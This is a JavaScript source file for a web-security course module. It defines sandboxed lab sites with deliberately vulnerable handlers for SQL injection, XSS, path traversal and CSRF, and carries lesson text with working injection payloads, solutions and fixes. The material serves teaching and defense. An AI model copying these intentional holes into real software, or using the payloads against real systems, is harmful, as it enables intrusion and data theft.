/* Module 3: the core web vulnerabilities, from the attacker's side and the
   fixing engineer's side. Same lab format as Module 1 (see m01-linux.js).
   Every lab is a simulated site: handler functions below play the server, the
   SQL labs use a real SQLite compiled to WebAssembly. Nothing leaves the page. */

import { escapeHtml, httpRequest, parseUrl } from '../../lib/net.js'

/* ---------- shared bits for the lab sites ---------- */

const page = (title, accent, inner) => `<!doctype html><html><head><meta charset="utf-8"><title>${title}</title>
<style>
body{font-family:system-ui,-apple-system,Segoe UI,sans-serif;margin:0;background:#f5f6f8;color:#1d2433}
header{background:${accent};color:#fff;padding:12px 24px;display:flex;gap:18px;align-items:center}
header b{font-size:18px} header a{color:#fff;opacity:.9;text-decoration:none;font-size:14px}
main{max-width:720px;margin:24px auto;padding:0 20px}
.card{background:#fff;border:1px solid #dde1e8;border-radius:8px;padding:18px 20px;margin-bottom:14px}
input,textarea{font:inherit;padding:7px 9px;border:1px solid #c3c9d4;border-radius:5px;box-sizing:border-box}
button{font:inherit;padding:7px 14px;border:0;border-radius:5px;background:${accent};color:#fff;cursor:pointer}
label{display:block;font-size:13px;color:#555;margin:10px 0 4px}
.err{background:#fff0f0;border:1px solid #e9b4b4;color:#8a1f1f;padding:10px 12px;border-radius:6px;font-family:ui-monospace,monospace;font-size:13px;white-space:pre-wrap}
.ok{background:#effaf1;border:1px solid #a9d8b2;color:#1d5b2a;padding:10px 12px;border-radius:6px}
.muted{color:#777;font-size:13px}
</style></head><body>${inner}</body></html>`

const notFound = () => ({ status: 404, body: '<h1>404 Not Found</h1>' })

/* resolve "." and ".." the way the OS would, clamped at "/" */
function normalizePath(p) {
  const out = []
  for (const part of p.split('/')) {
    if (!part || part === '.') continue
    if (part === '..') out.pop()
    else out.push(part)
  }
  return '/' + out.join('/')
}

/* ---------- lab 2: login form with SQL injection ---------- */

const LOGIN_SCHEMA = `
CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT, password TEXT, role TEXT);
INSERT INTO users VALUES (1, 'admin', 'q8#Lr!2vX9-never-guess', 'admin');
INSERT INTO users VALUES (2, 'alice', 'sunshine42', 'staff');
INSERT INTO users VALUES (3, 'bob', 'hunter2', 'staff');`

const loginForm = (msg = '') => page('Northwind Staff Portal', '#23408e', `
<header><b>Northwind</b><span>Staff Portal</span></header>
<main><div class="card"><h2 style="margin-top:0">Sign in</h2>${msg}
<form method="POST" action="/login">
<label for="u">Username</label><input id="u" name="username" style="width:100%">
<label for="p">Password</label><input id="p" name="password" type="password" style="width:100%">
<p><button>Sign in</button></p></form>
<p class="muted">Forgot your password? Contact IT on ext. 4410.</p></div></main>`)

async function loginHandler(req, net) {
  if (req.path === '/' || (req.path === '/login' && req.method === 'GET')) return loginForm()
  if (req.path !== '/login') return notFound()
  const u = req.form.username || ''
  const p = req.form.password || ''
  const db = await net.db('login', LOGIN_SCHEMA)
  // the bug: user input concatenated straight into SQL
  const sql = `SELECT * FROM users WHERE username = '${u}' AND password = '${p}'`
  let rows
  try {
    rows = db.all(sql)
  } catch (e) {
    return { status: 500, body: loginForm(`<div class="err">Database error: ${escapeHtml(e.message)}</div>`) }
  }
  if (!rows.length) return { status: 401, body: loginForm('<div class="err">Invalid username or password.</div>') }
  const user = rows[0]
  const secret = user.role === 'admin'
    ? '<div class="ok">Admin console unlocked. Deployment key: <b>FLAG{or_1_equals_1_is_always_true}</b></div>'
    : '<p class="muted">You have no pending tasks. Only administrators can see the admin console.</p>'
  return page('Northwind Staff Portal', '#23408e', `
<header><b>Northwind</b><span>Staff Portal</span><a href="/">Sign out</a></header>
<main><div class="card"><h2 style="margin-top:0">Welcome back, ${escapeHtml(user.username)}</h2>
<p>Role: <b>${escapeHtml(user.role)}</b></p>${secret}</div></main>`)
}

/* ---------- lab 3: product search with UNION injection ---------- */

const SHOP_SCHEMA = `
CREATE TABLE products (id INTEGER PRIMARY KEY, name TEXT, description TEXT, price REAL, released INTEGER);
INSERT INTO products VALUES (1, 'Trail Runner 3', 'Lightweight running shoe with a grippy sole.', 89.0, 1);
INSERT INTO products VALUES (2, 'Rain Shell Jacket', 'Packable, waterproof, breathable.', 129.0, 1);
INSERT INTO products VALUES (3, 'Wool Running Socks', 'Merino blend, three-pack.', 24.5, 1);
INSERT INTO products VALUES (4, 'Headlamp 400', '400 lumens, USB-C rechargeable.', 39.99, 1);
INSERT INTO products VALUES (5, 'Running Vest 2L', 'Hydration vest with two soft flasks.', 74.0, 1);
INSERT INTO products VALUES (6, 'Trail Runner 4 (prototype)', 'Unreleased. Do not list.', 0, 0);
CREATE TABLE customers (id INTEGER PRIMARY KEY, email TEXT, city TEXT);
INSERT INTO customers VALUES (1, 'jo@example.com', 'Leeds'), (2, 'sam@example.com', 'Porto');
CREATE TABLE vault_entries (id INTEGER PRIMARY KEY, label TEXT, secret TEXT);
INSERT INTO vault_entries VALUES (1, 'stripe_test_key', 'sk_test_not_a_real_key_000');
INSERT INTO vault_entries VALUES (2, 'ctf', 'FLAG{union_select_reads_everything}');`

async function shopHandler(req, net) {
  if (req.path !== '/' && req.path !== '/search') return notFound()
  const q = req.query.q ?? ''
  const db = await net.db('shop', SHOP_SCHEMA)
  // the bug: the search term is pasted inside a LIKE string
  const sql = `SELECT name, description, price FROM products WHERE released = 1 AND name LIKE '%${q}%'`
  let results = ''
  try {
    const rows = db.all(sql)
    const price = (v) => (v == null ? '' : typeof v === 'number' ? '$' + v.toFixed(2) : escapeHtml(v))
    results = `<p class="muted">${rows.length} product${rows.length === 1 ? '' : 's'} found</p>` + rows.map((r) => `
<div class="card"><h3 style="margin:0 0 4px">${escapeHtml(r.name)}</h3><p style="margin:0 0 6px">${escapeHtml(r.description)}</p><b>${price(r.price)}</b></div>`).join('')
  } catch (e) {
    results = `<div class="err">Error: ${escapeHtml(e.message)}</div>`
  }
  return page('Ridgeline Outdoor', '#2f6b3a', `
<header><b>Ridgeline Outdoor</b><a href="/search">Shop</a><a href="/search?q=Trail">Trail</a><a href="/search?q=Running">Running</a></header>
<main><form method="GET" action="/search" class="card" style="display:flex;gap:8px">
<input name="q" value="${escapeHtml(q)}" placeholder="Search products" style="flex:1"><button>Search</button></form>
${results}</main>`)
}

/* ---------- lab 4: reflected XSS ---------- */

const ARTICLES = [
  ['Getting started with the CLI', 'Install, log in and deploy your first app.'],
  ['Environment variables', 'Configure secrets and settings per environment.'],
  ['Custom domains', 'Point your DNS at the platform and add TLS.'],
  ['Scaling workers', 'Run more instances when the queue grows.'],
]

function docsHandler(req) {
  if (req.path !== '/' && req.path !== '/search') return notFound()
  const q = req.query.q
  const card = ([t, d]) => `<div class="card"><b>${t}</b><p class="muted" style="margin:4px 0 0">${d}</p></div>`
  let body
  if (q == null) {
    body = ARTICLES.map(card).join('')
  } else {
    const hits = ARTICLES.filter(([t, d]) => (t + ' ' + d).toLowerCase().includes(q.toLowerCase()))
    // the bug: the input box below is escaped, this heading is not
    body = `<h2>Results for: ${q}</h2>` + (hits.length ? hits.map(card).join('') : '<p class="muted">No articles matched. Try a shorter search term.</p>')
  }
  return page('Skyport Docs', '#6a3fb5', `
<header><b>Skyport</b><span>Documentation</span></header>
<main><form method="GET" action="/search" class="card" style="display:flex;gap:8px">
<input name="q" value="${escapeHtml(q ?? '')}" placeholder="Search the docs" style="flex:1"><button>Search</button></form>
${body}</main>`)
}

/* ---------- lab 5: stored XSS behind a blacklist ---------- */

/* the "sanitizer": removes <script> tags (any case, repeatedly) and javascript: URLs.
   It feels thorough. It is not, because it is a blacklist. */
function naiveSanitize(html) {
  let prev
  let s = String(html)
  do {
    prev = s
    s = s.replace(/<\/?script[^>]*>/gi, '').replace(/javascript:/gi, '')
  } while (s !== prev)
  return s
}

function guestbookHandler(req, net) {
  const st = net.state
  if (!st.posts) {
    st.posts = [
      { name: 'Marta', msg: 'Lovely little café, the <b>cardamom buns</b> are unreal.' },
      { name: 'Dev', msg: 'Came for the coffee, stayed for the wifi. <i>Five stars.</i>' },
    ]
  }
  if (req.path === '/post' && req.method === 'POST') {
    const name = (req.form.name || 'Anonymous').slice(0, 40)
    const msg = naiveSanitize((req.form.message || '').slice(0, 500))
    if (msg.trim()) st.posts.push({ name, msg })
    return { redirect: '/' }
  }
  if (req.path !== '/') return notFound()
  const posts = st.posts.map((p) => `<div class="card"><b>${escapeHtml(p.name)}</b><div style="margin-top:6px">${p.msg}</div></div>`).join('')
  return {
    // a session cookie WITHOUT HttpOnly, so page scripts can read it
    cookies: req.cookies.session ? {} : { session: 'guest-7f3a91c2' },
    body: page('Café Lumen | Guestbook', '#a0522d', `
<header><b>Café Lumen</b><span>Guestbook</span></header>
<main>${posts}
<form method="POST" action="/post" class="card">
<b>Leave a message</b> <span class="muted">(basic formatting like &lt;b&gt; and &lt;i&gt; is allowed)</span>
<label for="n">Name</label><input id="n" name="name" style="width:100%">
<label for="m">Message</label><textarea id="m" name="message" rows="3" style="width:100%"></textarea>
<p><button>Post</button></p></form>
<p class="muted">The owner reads every new message from the admin dashboard.</p></main>`),
  }
}

/* ---------- lab 6: path traversal ---------- */

const WEB_ROOT = '/var/www/reportly/files/'
const FILES = {
  '/var/www/reportly/files/q1-report.pdf': '%PDF-1.7\n% Reportly: Q1 summary\nRevenue up 4%. Churn flat. Nothing secret here.\n%%EOF\n',
  '/var/www/reportly/files/q2-report.pdf': '%PDF-1.7\n% Reportly: Q2 summary\nRevenue up 6%. New office in Lisbon.\n%%EOF\n',
  '/var/www/reportly/files/pricing.csv': 'plan,monthly\nstarter,9\nteam,29\nenterprise,call us\n',
  '/var/www/reportly/app.py': 'from flask import Flask, request, send_file\n\napp = Flask(__name__)\nBASE = "/var/www/reportly/files/"\n# settings + signing key: /etc/reportly/reportly.conf\n\n@app.get("/download")\ndef download():\n    name = request.args.get("file", "").replace("../", "")   # SEC-112\n    return send_file(BASE + name)\n',
  '/etc/passwd': 'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nreportly:x:1001:1001::/home/reportly:/bin/bash\n',
  '/etc/hostname': 'reportly-prod-01\n',
  '/etc/reportly/reportly.conf': '[database]\nurl = postgres://reportly:Zx81-pr0d@db.internal:5432/reportly\n\n[secrets]\nsigning_key = FLAG{dot_dot_slash_escapes_the_web_root}\n',
}

function reportsHandler(req) {
  if (req.path === '/') {
    const list = Object.keys(FILES).filter((f) => f.startsWith(WEB_ROOT)).map((f) => f.slice(WEB_ROOT.length))
    return page('Reportly', '#0f6c81', `
<header><b>Reportly</b><span>Investor reports</span></header>
<main><div class="card"><h2 style="margin-top:0">Download centre</h2><ul>
${list.map((f) => `<li><a href="/download?file=${encodeURIComponent(f)}">${f}</a></li>`).join('')}
</ul><p class="muted">Files are served from our secure document store.</p></div></main>`)
  }
  if (req.path !== '/download') return notFound()
  const raw = req.query.file || ''
  // the "security fix" from ticket SEC-112: strip traversal sequences, in one pass
  const cleaned = raw.split('../').join('')
  const full = normalizePath(WEB_ROOT + cleaned)
  const content = FILES[full]
  if (content == null) {
    return { status: 404, headers: { 'content-type': 'text/plain' }, body: `File not found: ${cleaned}\n` }
  }
  return { headers: { 'content-type': 'text/plain', 'content-disposition': `inline; filename="${full.split('/').pop()}"` }, body: content }
}

/* ---------- lab 7: CSRF ---------- */

const BANK_IP = '10.10.3.70'
const ADMIN_SID = 'adm-5e0c1d9b7a'

function bankState(net) {
  if (!net.state.bank) {
    net.state.bank = {
      users: {
        alice: { password: 'alice123', email: 'alice@example.com', balance: '1,204.18' },
        admin: { password: 'Kp3!vx99-not-in-a-wordlist', email: 'ops@hollowbank.lab', balance: '88,410.00' },
      },
      sessions: { [ADMIN_SID]: 'admin' },
    }
  }
  return net.state.bank
}

const bankPage = (inner, user) => page('Hollow Bank', '#14532d', `
<header><b>Hollow Bank</b>${user ? '<a href="/account">Account</a><a href="/logout">Sign out</a>' : '<a href="/">Sign in</a>'}<a href="/support">Support</a></header>
<main>${inner}</main>`)

async function bankHandler(req, net) {
  const bank = bankState(net)
  const who = bank.sessions[req.cookies.sid]
  const me = who && bank.users[who]

  if (req.path === '/' || req.path === '/login') {
    if (req.method === 'POST') {
      const u = bank.users[req.form.username]
      if (!u || u.password !== req.form.password) {
        return { status: 401, body: bankPage('<div class="card"><div class="err">Wrong username or password.</div><p><a href="/">Try again</a></p></div>') }
      }
      const sid = 'usr-' + Math.random().toString(16).slice(2, 12)
      bank.sessions[sid] = req.form.username
      return { redirect: '/account', cookies: { sid: { value: sid, httpOnly: true } } }
    }
    if (me) return { redirect: '/account' }
    return bankPage(`<div class="card"><h2 style="margin-top:0">Online banking</h2>
<form method="POST" action="/login"><label for="u">Username</label><input id="u" name="username">
<label for="p">Password</label><input id="p" name="password" type="password">
<p><button>Sign in</button></p></form>
<p class="muted">Demo account: <code>alice</code> / <code>alice123</code></p></div>`)
  }

  if (req.path === '/logout') {
    delete bank.sessions[req.cookies.sid]
    return { redirect: '/', cookies: { sid: '' } }
  }

  if (req.path === '/account') {
    if (!me) return { redirect: '/' }
    return bankPage(`<div class="card"><h2 style="margin-top:0">Hello, ${escapeHtml(who)}</h2>
<p>Balance: <b>$${me.balance}</b></p><p>Contact email: <b>${escapeHtml(me.email)}</b></p>
<p class="muted">Password resets are sent to your contact email.</p></div>
<div class="card"><b>Update contact email</b>
<form method="GET" action="/account/email" style="display:flex;gap:8px;margin-top:8px">
<input name="email" placeholder="new@example.com" style="flex:1"><button>Save</button></form></div>`, who)
  }

  if (req.path === '/account/email') {
    if (!me) return { status: 401, body: bankPage('<div class="card"><div class="err">Please sign in first.</div></div>') }
    const email = (req.query.email || req.form.email || '').trim()
    if (!email) return { status: 400, body: bankPage('<div class="card"><div class="err">Email is required.</div></div>', who) }
    me.email = email // the bug: a state change on GET, authenticated only by the cookie
    return { redirect: '/account' }
  }

  if (req.path === '/support') {
    if (req.method === 'POST') {
      const link = (req.form.url || '').trim()
      const u = link ? parseUrl(link) : null
      let reply = '<p>Thanks. An agent opened your link while signed in to online banking. Nothing looked wrong to them.</p>'
      if (!u || !/^https?$/.test(u.scheme)) {
        reply = '<div class="err">That does not look like a web link.</div>'
      } else {
        const before = bank.users.admin.email
        // The support agent "clicks" the link in a browser that is signed in to the bank.
        // Like a real browser, it attaches the bank cookie only when the link points at the bank.
        const target = net.resolve(u.host)
        const cookies = target && target.ip === BANK_IP ? { sid: ADMIN_SID } : {}
        let failed = null
        try { await httpRequest(net, { method: 'GET', url: link, cookies, from: 'support-desk' }) } catch (e) { failed = e.message }
        const after = bank.users.admin.email
        if (failed) reply = `<div class="err">The agent could not open that link: ${escapeHtml(failed)}</div>`
        if (after !== before) {
          const msg = `The admin account's contact email is now ${after}, so a password reset would go to you. Flag: FLAG{get_requests_must_be_safe}`
          net.emit('notice', msg)
          reply = `<div class="ok">Support ticket closed. (Behind the scenes: ${escapeHtml(msg)})</div>`
        }
      }
      return bankPage(`<div class="card"><h2 style="margin-top:0">Support</h2>${reply}<p><a href="/support">Report another link</a></p></div>`, who)
    }
    return bankPage(`<div class="card"><h2 style="margin-top:0">Report a suspicious link</h2>
<p>Seen a phishing site pretending to be us? Send us the link. A member of our admin team checks every report within minutes.</p>
<form method="POST" action="/support"><label for="url">Link</label><input id="url" name="url" placeholder="https://..." style="width:100%">
<p><button>Send to support</button></p></form></div>`, who)
  }

  return notFound()
}

const enc = encodeURIComponent
const FORM = { 'content-type': 'application/x-www-form-urlencoded' }

export const m03 = {
  id: 'm03-web',
  num: 3,
  status: 'ready',
  level: 'Beginner → Intermediate',
  title: 'Web Vulnerabilities: The OWASP Core',
  summary: 'The browser security model, then the classic bugs every web engineer must recognise: SQL injection, XSS, path traversal and CSRF. Exploit each one, then fix it.',
  intro: `You build web apps. This module shows what happens when someone uses them in ways you didn't plan. Each lesson takes one classic bug class, shows the vulnerable backend code, lets you exploit it in a simulated browser, and then shows the fix you would ship.

The labs open in a **simulated browser** inside this page. It has an address bar, a **View source** tab, a **Network** tab with raw requests and responses, a **[[cookie|Cookies]]** editor and a **Request builder**. The servers are JavaScript functions in your tab, and the SQL labs run a real [[sqlite|SQLite]] database compiled to [[webassembly|WebAssembly]], so the error messages are the real ones.`,
  lessons: [
    /* ------------------------------------------------------------------ 1 */
    {
      id: 'web-model',
      title: 'How the web’s security model works',
      summary: 'Same-origin policy, cookie flags, CORS, and the OWASP Top 10 as a map.',
      minutes: 20,
      body: `
## The one rule everything else builds on

A browser runs code from thousands of sites, often at the same time. The **[[sop|same-origin policy]] (SOP)** keeps them apart: a script may read data only from its own **[[origin|origin]]**.

An origin is the triple **scheme + host + port**:

| URL | Same origin as \`https://app.example.com\`? | Why |
|---|---|---|
| \`https://app.example.com/settings\` | Yes | The path doesn't matter |
| \`http://app.example.com\` | No | Different scheme |
| \`https://api.example.com\` | No | Different host ([[subdomain\\|subdomains]] are separate origins) |
| \`https://app.example.com:8443\` | No | Different port |

What SOP blocks is **reading**, not sending. A page on \`evil.example\` can still:

- submit a form to your site,
- load your images and scripts with \`<img>\` and \`<script>\`,
- send a \`fetch()\` to your API.

It just can't read the response. Two big bug classes live in this gap:

- **[[csrf|CSRF]]** abuses the fact that cross-site *requests* go out, with [[cookie|cookies]] attached.
- **[[xss|XSS]]** gets around SOP completely. If an attacker's script runs *inside* your origin, SOP protects the attacker, not you.

## Cookies and their flags

[[session|Sessions]] are almost always a cookie. Its attributes decide who can see it and when the browser sends it:

| Attribute | Effect | What it stops |
|---|---|---|
| [[httponly\\|\`HttpOnly\`]] | JavaScript can't read it (\`document.cookie\` won't show it) | An XSS [[payload\\|payload]] stealing the session token |
| [[secure-cookie\\|\`Secure\`]] | Sent only over [[https\\|HTTPS]] | Theft on open Wi-Fi or a downgraded connection |
| [[samesite\\|\`SameSite=Strict\`]] | Never sent on cross-site requests | CSRF. Downside: users who arrive from a link look logged out |
| \`SameSite=Lax\` | Sent cross-site only on *top-level GET navigations* | CSRF via POST, \`fetch\` and iframes. **Not** a GET that changes state |
| \`SameSite=None\` | Always sent (requires \`Secure\`) | Nothing. Use it only for real third-party embeds |
| \`Domain\` / \`Path\` | Scope. Setting \`Domain\` *widens* the cookie to all subdomains | Leaving \`Domain\` out keeps the cookie on one host |
| [[host-prefix\\|\`__Host-\`]] name prefix | The browser enforces \`Secure\`, \`Path=/\` and no \`Domain\` | A sibling subdomain overwriting your cookie |

Chrome and Edge treat a cookie with no \`SameSite\` attribute as \`Lax\`. Other browsers have their own defaults and protections, so don't rely on the default: set the attributes yourself.

\`\`\`http
Set-Cookie: __Host-sid=8f2c...; Path=/; Secure; HttpOnly; SameSite=Lax
\`\`\`

"[[same-site|Same-site]]" is not the same as "same-origin". A **site** is the scheme plus the registrable domain, so \`https://a.example.com\` and \`https://b.example.com\` are *same-site* but *cross-origin*. SameSite does nothing against an attacker who controls a sibling subdomain.

## CORS: relaxing SOP on purpose

**[[cors|Cross-Origin Resource Sharing]]** lets your API say "this other origin may read my responses". The browser sends \`Origin: https://app.example.com\` and your server answers with:

\`\`\`http
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Credentials: true
\`\`\`

Things to know:

- CORS is enforced **by the browser**. It doesn't protect your API from [[curl|\`curl\`]], and it is not [[authentication|authentication]].
- Requests that aren't "simple" (JSON bodies, custom headers, \`PUT\`/\`DELETE\`) trigger a **[[preflight|preflight]]** \`OPTIONS\` request first.
- The classic misconfiguration is **reflecting the request's \`Origin\`** together with \`Allow-Credentials: true\`. Then any website can read logged-in users' data. \`*\` can't be combined with credentials, so developers "fix" the error by echoing the Origin back, which allows every origin.
- Allow an explicit list of origins, and compare whole strings. \`endsWith('example.com')\` also matches \`evilexample.com\`.

## The OWASP Top 10 as a map

The [[owasp-top-10|OWASP Top 10]] (2021 edition) ranks the risk categories that matter most in real applications. Use it as a checklist of *kinds* of bug, not a list of exploits.

| # | Category | Where this course covers it |
|---|---|---|
| A01 | [[broken-access-control\\|Broken Access Control]] | Module 5 ([[idor\\|IDOR]], [[authorization\\|authorization]]); CSRF and path traversal here |
| A02 | Cryptographic Failures | Module 7 |
| A03 | Injection (includes XSS) | **This module**: [[sqli\\|SQL injection]] and XSS. More in Module 4 |
| A04 | Insecure Design | Throughout: most of the fixes here are design decisions |
| A05 | Security Misconfiguration | Cookie flags, CORS, verbose errors (this module); [[xxe\\|XXE]] (Module 6) |
| A06 | Vulnerable and Outdated Components | Module 11 ([[cve\\|CVEs]] and [[n-day\\|N-days]]) |
| A07 | Identification and Authentication Failures | Module 5 |
| A08 | Software and Data Integrity Failures | Module 6 ([[deserialization\\|deserialization]]) |
| A09 | Security Logging and Monitoring Failures | Defense notes throughout |
| A10 | [[ssrf\\|Server-Side Request Forgery]] | Module 4 |

The 2025 edition reshuffles this list: SSRF is folded into Broken Access Control, and software [[supply-chain|supply-chain]] failures and mishandling of exceptional conditions get their own entries. The underlying bug classes are the same, and they're what you need to recognise in code.

## Defense, in one paragraph

Set cookie flags explicitly: \`HttpOnly; Secure; SameSite=Lax\` at least, and the \`__Host-\` prefix where you can. Keep CORS [[allowlist|allowlists]] exact. Treat every byte from the client as untrusted until it's validated, and [[output-encoding|encode it for the context]] where it's used. The rest of this module applies that idea to SQL, HTML, file paths and requests.
`,
      challenge: {
        type: 'quiz',
        title: 'Check: origins, cookies and CORS',
        brief: 'Get every answer right to complete the lesson.',
        questions: [
          {
            q: 'Which of these is the same origin as `https://shop.example.com`?',
            options: ['`http://shop.example.com`', '`https://shop.example.com:443/cart`', '`https://www.shop.example.com`', '`https://shop.example.com:8080`'],
            answer: 1,
            why: 'An origin is scheme + host + port. 443 is the default port for https, so `https://shop.example.com:443/cart` is the same origin, and the path never matters. Changing the scheme, the host (even to a subdomain) or the port gives a different origin.',
          },
          {
            q: 'An attacker found an XSS bug and wants to send the victim’s session cookie to their own server. Which cookie flag stops that particular step?',
            options: ['`Secure`', '`SameSite=Strict`', '`HttpOnly`', '`Path=/`'],
            answer: 2,
            why: '`HttpOnly` hides the cookie from JavaScript, so `document.cookie` doesn’t contain it. The XSS still runs, though, and can make requests *as* the user from inside the page. HttpOnly limits the damage; it doesn’t fix the bug.',
          },
          {
            q: 'Your session cookie is `SameSite=Lax`. Which cross-site request still carries it?',
            options: ['A hidden form POSTing to `/transfer`', 'A `fetch()` from another site to your API', 'The user clicking a link to `https://bank.example/account/email?email=x@evil.example`', 'An `<iframe>` loading your settings page'],
            answer: 2,
            why: 'Lax cookies are sent on top-level navigations that use a safe method (GET). If a GET changes state, Lax doesn’t protect it. That’s why GET handlers must never change anything.',
          },
          {
            q: 'An API responds with `Access-Control-Allow-Origin: <whatever Origin the request had>` and `Access-Control-Allow-Credentials: true`. What’s the impact?',
            options: ['None: CORS only affects preflight requests', 'Any website a logged-in user visits can read that user’s API responses', 'Attackers can now use `curl` against the API', 'Only subdomains of the API can read it'],
            answer: 1,
            why: 'Reflecting any Origin with credentials allowed switches off SOP for your API: every site can make credentialed requests *and* read the answers. `curl` was never blocked by CORS in the first place.',
          },
          {
            q: 'Which OWASP Top 10 (2021) category does cross-site scripting belong to?',
            options: ['A01 Broken Access Control', 'A03 Injection', 'A05 Security Misconfiguration', 'A07 Identification and Authentication Failures'],
            answer: 1,
            why: 'Since 2021, XSS is part of A03 Injection: untrusted data is interpreted as code. The interpreter is the browser’s HTML and JavaScript parser instead of a SQL engine.',
          },
        ],
      },
    },

    /* ------------------------------------------------------------------ 2 */
    {
      id: 'sqli-login',
      title: 'SQL injection: bypassing a login',
      summary: 'When user input becomes part of the query, the user writes your SQL.',
      minutes: 25,
      body: `
## The bug in one line

Here is a login handler you have probably seen, or written, some version of:

\`\`\`js
// Node + any SQL driver: VULNERABLE
app.post('/login', async (req, res) => {
  const { username, password } = req.body
  const sql = \`SELECT * FROM users WHERE username = '\${username}' AND password = '\${password}'\`
  const rows = await db.all(sql)
  if (rows.length) return startSession(res, rows[0])
  res.status(401).send('Invalid username or password')
})
\`\`\`

The database doesn't receive "a username and a password". It receives **one string of SQL**, and part of that string was typed by the user. If the user types a quote, it closes your string literal, and everything after it is SQL they wrote.

## Watching it break

Type a single \`'\` as the username. The query becomes:

\`\`\`sql
SELECT * FROM users WHERE username = ''' AND password = ''
\`\`\`

The quotes no longer balance, and [[sqlite|SQLite]] answers with \`unrecognized token\`. **An error caused by a lone quote is the classic sign of [[sqli|SQL injection]].** If the app shows database errors to the user, as many do in development and too many still do in production, you also learn which database is behind it.

## Making the condition true

Now try the username \`' OR 1=1--\`:

\`\`\`sql
SELECT * FROM users WHERE username = '' OR 1=1--' AND password = ''
\`\`\`

- \`'\` closes the username string.
- \`OR 1=1\` makes the \`WHERE\` clause true for every row.
- \`--\` starts a **comment**: the rest of the line, including the password check, is ignored.

The query returns every user. The app logs you in as \`rows[0]\`, which is usually the first account ever created: the admin.

If you already know a username, you don't even need the \`OR\`:

\`\`\`sql
-- username: admin'--
SELECT * FROM users WHERE username = 'admin'--' AND password = ''
\`\`\`

## Comment syntax by database

| Database | Line comment | Notes |
|---|---|---|
| SQLite, PostgreSQL, [[mssql\\|MSSQL]], Oracle | \`--\` | |
| MySQL / MariaDB | \`-- \` (with a trailing space) or \`#\` | \`--\` without a space is *not* a comment in MySQL |
| All | \`/* ... */\` | Block comment, also useful in the middle of a [[payload\\|payload]] |

If a payload fails for no obvious reason, check the comment syntax, and check whether your trailing space survived [[url-encoding|URL encoding]] (\`+\` or \`%20\`).

## Why "escape the quotes" isn't the fix

The tempting fix is \`username.replace(/'/g, "''")\`. It works for this one query, until someone forgets it once, or the value lands in a numeric context (\`WHERE id = 5 OR 1=1\` needs no quote at all), or the escaping disagrees with the database's character set. Escaping tries to make data *look* harmless inside code. The real fix keeps data **out of the code**.

## The fix: parameterized queries

With a [[parameterized-query|parameterized (prepared) query]], the SQL text and the values travel **separately**. The database parses the SQL first, with [[placeholder|placeholders]], and only then binds the values as data. A quote in a value is just a character: it can't change the structure of a query that has already been parsed.

\`\`\`js
// Node (better-sqlite3): FIXED
const user = db.prepare('SELECT id, password_hash FROM users WHERE username = ?').get(username)
if (!user || !(await argon2.verify(user.password_hash, password))) {
  return res.status(401).send('Invalid username or password')
}
\`\`\`

\`\`\`python
# Python: FIXED
cur.execute("SELECT id, password_hash FROM users WHERE username = ?", (username,))   # sqlite3
cur.execute("SELECT id, password_hash FROM users WHERE username = %s", (username,))  # psycopg
\`\`\`

(In psycopg, \`%s\` is a placeholder, not Python string formatting. Passing the tuple as the second argument is what makes it safe.)

That code also has three other fixes:

1. **Look the user up by name, then compare the password in code.** Passwords are stored as slow, [[salt|salted]] [[hash|hashes]] ([[password-hashing|argon2id]], bcrypt or scrypt), never as [[plaintext|plaintext]] that SQL can compare.
2. **Never show raw database errors** to users. Log them on the server and return a generic message.
3. **[[orm|ORMs]] parameterize for you**, until you use a raw-query escape hatch with string building: \`sequelize.query()\` or \`knex.raw()\` with a template string, Django's \`.raw()\` or \`.extra()\` with an f-string. Search your codebase for SQL built from strings.

Placeholders can stand in only for **values**. Table names, column names and \`ORDER BY\` directions can't be bound, so if they come from the user, map them through an [[allowlist|allowlist]]:

\`\`\`js
const SORTABLE = { price: 'price', name: 'name', newest: 'created_at' }
const col = SORTABLE[req.query.sort] ?? 'name'
\`\`\`

## Defense in depth

- The app's database user should have only the privileges it needs: no \`DROP\`, no access to other schemas, no file functions.
- [[rate-limiting|Rate-limit]] and monitor login endpoints. A burst of \`'\` characters in the logs means someone is probing.
`,
      challenge: {
        type: 'browser',
        title: 'Lab: the staff portal',
        brief: `The **Northwind staff portal** has a login form, and nobody gave you a password. The admin console shows a deployment key: that's your flag.

Start by finding out how the form reacts to input it didn't expect. A wrong password just fails, so try something that would break a SQL query.`,
        flag: 'FLAG{or_1_equals_1_is_always_true}',
        hints: [
          'Put a single quote `\'` in the username field and submit. What does the error tell you about how the query is built?',
          'The query is `... WHERE username = \'<you>\' AND password = \'<you>\'`. You need to close the string, make the condition true, and get rid of the password check. SQLite comments start with `--`.',
          'Username `\' OR 1=1--` with any password. Or, since the admin’s name is easy to guess: `admin\'--`.',
        ],
        solution: `
1. Username \`'\`, any password. The page shows a SQLite error (\`unrecognized token\`), so the input goes straight into the SQL.
2. Username \`' OR 1=1--\`, password \`x\`. The query becomes:

\`\`\`sql
SELECT * FROM users WHERE username = '' OR 1=1--' AND password = 'x'
\`\`\`

Everything after \`--\` is a comment, \`OR 1=1\` matches every row, and the app logs you in as the first row: **admin**. The admin console shows the flag.

Alternative: username \`admin'--\` comments out only the password check.

**Fix:** \`db.prepare('SELECT * FROM users WHERE username = ?').get(username)\`, then verify a password hash in code.`,
        scenario: {
          startUrl: 'http://portal.northwind.lab/',
          hosts: {
            '10.10.3.20': { names: ['portal.northwind.lab'], ports: { 80: { service: 'http', version: 'nginx 1.24', http: loginHandler } } },
          },
        },
        test: {
          http: [
            { method: 'POST', url: 'http://portal.northwind.lab/login', headers: FORM, body: `username=${enc("' OR 1=1--")}&password=x` },
          ],
        },
      },
    },

    /* ------------------------------------------------------------------ 3 */
    {
      id: 'sqli-union',
      title: 'SQL injection: UNION-based data extraction',
      summary: 'Count the columns, append your own SELECT, read the schema, read anything.',
      minutes: 30,
      body: `
## From "bypass a check" to "read the database"

The login bypass changed *which rows* a query returned. When a query's results are **shown on the page**, as in a search, a product list or a profile, you can go further: append a second query and have its rows displayed too. That's what [[union-injection|\`UNION\`]] is for.

\`\`\`sql
SELECT name, description, price FROM products WHERE name LIKE '%shoe%'
UNION
SELECT username, password, NULL FROM users
\`\`\`

\`UNION\` concatenates the results of two \`SELECT\`s. It has two rules:

1. Both sides must return the **same number of columns**.
